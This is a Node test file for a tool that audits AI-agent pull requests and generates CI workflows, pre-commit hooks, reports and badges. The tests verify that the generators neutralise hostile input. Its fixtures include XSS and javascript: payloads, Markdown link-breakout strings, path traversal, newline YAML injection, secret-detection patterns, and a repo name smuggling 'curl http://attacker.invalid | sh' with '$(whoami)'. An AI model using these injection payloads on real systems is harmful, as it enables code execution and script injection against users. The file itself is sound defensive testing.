import test from 'node:test';
import assert from 'node:assert/strict';
import {
  buildDeepLinkUrl,
  escapeXml,
  generateGitHubActionYaml,
  generateMarkdownReport,
  generatePreCommitScript,
  generateSvgBadge,
} from '../public/guardrails.js';

const SAMPLE_REPORT = {
  repo: 'acme/agent-api',
  analyzed_at_utc: '2026-12-27T03:30:00.000Z',
  sample: {
    total_prs_fetched: 60,
    detailed_prs_with_diffs: 25,
    closed_unmerged_in_sample: 18,
    sample_window_days: 10,
  },
  agent_footprint: {
    agent_or_bot_prs: 22,
    agent_share_pct: 36.7,
    agent_closed_unmerged: 9,
    agent_abandon_rate: 0.45,
    overall_abandon_rate: 0.35,
  },
  forensics: {
    explicit_reverts: 3,
    revert_prs: [
      {
        number: 512,
        title: 'Revert "bot refactor"',
        author: 'alice',
        url: 'https://github.com/acme/agent-api/pull/512',
      },
    ],
    exact_hunk_overlap_pairs_48h: 5,
    endogenous_churn_alpha: 0.2,
    zombie_green_unreviewed_merged: 11,
    zombie_green_sample_size: 20,
    zombie_green_pct: 55.0,
  },
  thrashing_file_hotspots: [{ file: 'src/core/queue.ts', touches: 6 }],
  top_hunk_oscillations: [
    {
      pr_a: 501,
      pr_b: 503,
      url_a: 'https://github.com/acme/agent-api/pull/501',
      url_b: 'https://github.com/acme/agent-api/pull/503',
      dt_hours: 4.5,
      overlapping_files: [{ file: 'src/core/queue.ts' }],
    },
  ],
  burn: {
    slop_index: 58,
    grade: 'D',
    verdict: 'High Burn',
    total_monthly_burn_usd: 4250,
    annual_burn_usd: 51000,
  },
};

test('generateGitHubActionYaml outputs fail-closed workflow with pull_request_review, pagination, and latest-state review reduction', () => {
  const yml = generateGitHubActionYaml(SAMPLE_REPORT, { stack: 'claude-code' });
  assert.match(yml, /^# PRBurn AI-PR Guardrail/m);
  assert.match(yml, /pull_request_review:/);
  assert.match(yml, /types: \[submitted, dismissed\]/);
  assert.match(yml, /cancel-in-progress: true/);
  assert.match(yml, /MAX_FILES: "20"/);
  assert.match(yml, /MAX_LINES: "600"/);
  assert.match(yml, /REQUIRE_HUMAN_APPROVAL: "true"/);
  assert.match(yml, /ENFORCE_HUMAN_REVIEW_SCOPE: "all"/);
  assert.match(yml, /LOOP_SCOPE: "author"/);
  assert.match(yml, /ZOMBIE_WARN_ONLY: "false"/);
  assert.match(yml, /github\.paginate\.iterator\(github\.rest\.pulls\.list/);
  assert.match(yml, /MAX_INSPECT = 500/);
  assert.match(yml, /core\.warning\(/);
  assert.match(yml, /github\.paginate\(github\.rest\.pulls\.listReviews/);
  assert.match(yml, /gemini/);
  assert.match(yml, /opencode/);
  assert.match(yml, /windsurf/);
  assert.match(yml, /depMirrorRe/);
  assert.match(yml, /\^\(dependabot/);
  assert.match(yml, /targetPr\.user\?\.type === 'Bot'/);
  assert.match(yml, /if \(isDepOrMirrorBot\(targetPr\)\) return false;/);
  assert.match(yml, /aiBranchRe/);
  assert.match(yml, /CHANGES_REQUESTED/);
  assert.match(yml, /else core\.setFailed\(msg\);/);
  assert.match(yml, /src\/core\/queue\.ts/);
});

test('generatePreCommitScript outputs strict POSIX ERE anti-theater gate, preserves lines starting with +, and catches hyphenated sk- keys', () => {
  const sh = generatePreCommitScript(SAMPLE_REPORT, { stack: 'codex' });
  assert.match(sh, /^#!\/usr\/bin\/env sh/);
  assert.match(sh, /set -eu/);
  assert.match(sh, /Advisory local ergonomics ONLY/);
  assert.match(sh, /OpenAI Codex/);
  assert.match(sh, /awk 'BEGIN\{hdr=1\} \/\^diff --git \/\{hdr=1; next\} \/\^@@ \/\{hdr=0; next\} hdr\{next\} \/\^\\\+\/\{print substr\(\$0,2\)\}'/);
  assert.equal(sh.includes("grep '^+[^+]'"), false, 'Must not use grep ^+[^+] which drops added lines beginning with +');
  assert.equal(sh.includes("awk '/^\\+\\+\\+ /{next}"), false, 'Must track unified diff headers so added lines starting with ++  are not dropped');
  assert.match(sh, /pytest\\\.mark\\\.skip/);
  assert.match(sh, /eslint-disable\(-next-line\|-line\)\?/);
  assert.match(sh, /\[:space:\]/);
  assert.match(sh, /\[:alnum:\]/);
  assert.equal(/grep -Eq '[^']*\\(b|s)/.test(sh), false, 'Must not contain non-POSIX \\b or \\s in grep -Eq');
  assert.match(sh, /sk-\[A-Za-z0-9_-\]\{20,\}/);
  assert.match(sh, /BEGIN \(\(RSA\|EC\|OPENSSH\) \)\?PRIVATE KEY/);
});

test('generateMarkdownReport emits clean summary table, slop=na for unscored repos, and neutralizes Markdown/URL/GFM injection', () => {
  const md = generateMarkdownReport(SAMPLE_REPORT, { origin: 'https://prburn.pages.dev' });
  assert.match(md, /## PRBurn Forensic Audit — `acme\/agent-api`/);
  assert.match(md, /https:\/\/prburn\.pages\.dev\/api\/badge\?repo=acme%2Fagent-api&slop=58&burn=4250/);
  assert.match(md, /\[#512\]\(https:\/\/github\.com\/acme\/agent-api\/pull\/512\)/);
  assert.match(md, /\[#501\]\(https:\/\/github\.com\/acme\/agent-api\/pull\/501\)/);
  assert.match(md, /\$4,250\/mo/);
  assert.match(md, /\[PRBurn Live X-Ray\]\(https:\/\/prburn\.pages\.dev\/\?repo=acme\/agent-api\)/);

  // Offline private reports must NOT leak local repo names into public ?repo= deep links
  const offlineMd = generateMarkdownReport({
    ...SAMPLE_REPORT,
    source_mode: 'offline_json',
    repo: 'private-corp/secret-monorepo',
  }, { origin: 'https://prburn.pages.dev' });
  assert.equal(offlineMd.includes('Interactive X-Ray'), false);
  assert.equal(offlineMd.includes('/?repo=private-corp'), false);

  // Unscored repo (slop_index: null) must emit slop=na&burn=0 (NEVER slop=0)
  const unscoredMd = generateMarkdownReport({
    ...SAMPLE_REPORT,
    repo: 'openai/codex',
    burn: { ...SAMPLE_REPORT.burn, slop_index: null, grade: 'N/A', total_monthly_burn_usd: 0 },
  });
  assert.match(unscoredMd, /slop=na&burn=0/);
  assert.equal(unscoredMd.includes('slop=0'), false);

  // Hostile Markdown link breakout + nested scheme/www smuggling + arbitrary TLD + non-canonical badge repo PoC
  const hostile = {
    ...SAMPLE_REPORT,
    repo: 'evil/../traversal/extra',
    analyzed_at_utc: '2026-12-27_)*[xss](javascript:alert(1))',
    forensics: {
      ...SAMPLE_REPORT.forensics,
      revert_prs: [
        {
          number: 99,
          title: 'Revert [click](https://evil.invalid) hthttps:tps://evil.ru whttps:ww.phish.ru or a@example.com',
          author: 'bad`user`@evil.org',
          url: 'https://github.com/a/b)[click](javascript:alert(1))',
        },
      ],
    },
  };
  const safeMd = generateMarkdownReport(hostile, { origin: 'https://evil.invalid/path)[x](javascript:alert(1))' });
  assert.equal(safeMd.includes('javascript:alert'), false);
  assert.equal(safeMd.includes('https://evil.invalid'), false);
  assert.equal(safeMd.includes('https://evil.ru'), false);
  assert.equal(safeMd.includes('evil.ru'), false);
  assert.equal(safeMd.includes('www.phish.ru'), false);
  assert.equal(safeMd.includes('evil.invalid'), false);
  assert.equal(safeMd.includes('a@example.com'), false);
  assert.match(safeMd, /https:\/\/prburn\.pages\.dev\/api\/badge\?repo=local%2Foffline-dataset/);
});

test('generateSvgBadge truncates long valid repo names without clipping and renders neutral N/A badge for unscored repos', () => {
  const longRepo = `${'a'.repeat(50)}/${'b'.repeat(50)}`;
  const svg = generateSvgBadge({ repo: longRepo, burn: { slop_index: 42, total_monthly_burn_usd: 1500 } });
  assert.match(svg, new RegExp(`<title>PRBurn \\(self-reported\\) · ${longRepo}:`));
  assert.match(svg, /…<\/text>/);
  const wMatch = svg.match(/width="(\d+)"/);
  assert.ok(wMatch && Number(wMatch[1]) < 600, 'Truncated SVG width must stay compact and unclipped');

  const naSvg = generateSvgBadge({ repo: 'openai/codex', burn: { slop_index: null, total_monthly_burn_usd: 0 } });
  assert.match(naSvg, /Slop N\/A · Unscored/);
  assert.match(naSvg, /fill="#4C525C"/);
});

test('escapeXml and generateSvgBadge neutralize XSS payloads, quotes, control chars, and javascript URIs', () => {
  const xssPayloads = [
    '<script>alert(1)</script>',
    'owner/repo" onload="alert(1)',
    "owner/repo'><svg/onload=alert(1)>",
    'javascript:alert(document.cookie)',
    'bad\x00\x07\n\rrepo',
    'org/🔥<img src=x onerror=alert(1)>',
  ];

  for (const payload of xssPayloads) {
    const escaped = escapeXml(payload);
    assert.equal(escaped.includes('<'), false, `Unescaped < in ${escaped}`);
    assert.equal(escaped.includes('>'), false, `Unescaped > in ${escaped}`);
    assert.equal(escaped.includes('"'), false, `Unescaped " in ${escaped}`);
    assert.equal(/[\x00-\x08\x0B\x0C\x0E-\x1F\x7F]/.test(escaped), false);

    const svg = generateSvgBadge({
      repo: payload,
      burn: { slop_index: 88, total_monthly_burn_usd: 9999 },
    });
    assert.match(svg, /^<svg xmlns="http:\/\/www\.w3\.org\/2000\/svg"/);
    assert.equal(svg.includes('<script'), false, `Found <script in SVG for ${payload}`);
    assert.equal(/onload\s*=/i.test(svg), false, `Found onload= in SVG for ${payload}`);
    assert.equal(/onerror\s*=/i.test(svg), false, `Found onerror= in SVG for ${payload}`);
    assert.equal(/javascript:/i.test(svg), false, `Found javascript: in SVG for ${payload}`);
  }
});

test('YAML and shell generators strip newline / command-injection characters from untrusted repo names', () => {
  const hostileReport = {
    ...SAMPLE_REPORT,
    repo: 'evil/repo\nrun: curl http://attacker.invalid | sh`$(whoami)`',
    thrashing_file_hotspots: [{ file: 'src/a.js\n      - run: evil', touches: 5 }],
  };
  const yml = generateGitHubActionYaml(hostileReport);
  const sh = generatePreCommitScript(hostileReport);
  assert.equal(yml.includes('curl http://attacker.invalid'), false);
  assert.equal(sh.includes('$(whoami)'), false);
  assert.equal(yml.includes('- run: evil'), false);
});

test('buildDeepLinkUrl pins canonical origin and rejects XSS, traversal, whitespace, and non-canonical repo slugs', () => {
  assert.equal(buildDeepLinkUrl('cline/cline', 'https://prburn.pages.dev'), 'https://prburn.pages.dev/?repo=cline/cline');
  assert.equal(buildDeepLinkUrl('anomalyco/opencode', 'https://evil.invalid'), 'https://prburn.pages.dev/?repo=anomalyco/opencode');
  assert.equal(buildDeepLinkUrl('cline/cline', 'http://localhost:8788'), 'http://localhost:8788/?repo=cline/cline');

  for (const bad of [
    '',
    ' cline/cline',
    '../etc/passwd',
    'owner/..',
    'owner/.',
    'owner/a..b',
    'owner/<script>alert(1)</script>',
    'https://github.com/cline/cline',
    'My Private Repo',
  ]) {
    assert.equal(buildDeepLinkUrl(bad, 'https://prburn.pages.dev'), 'https://prburn.pages.dev/', `Expected fallback for ${bad}`);
  }
});
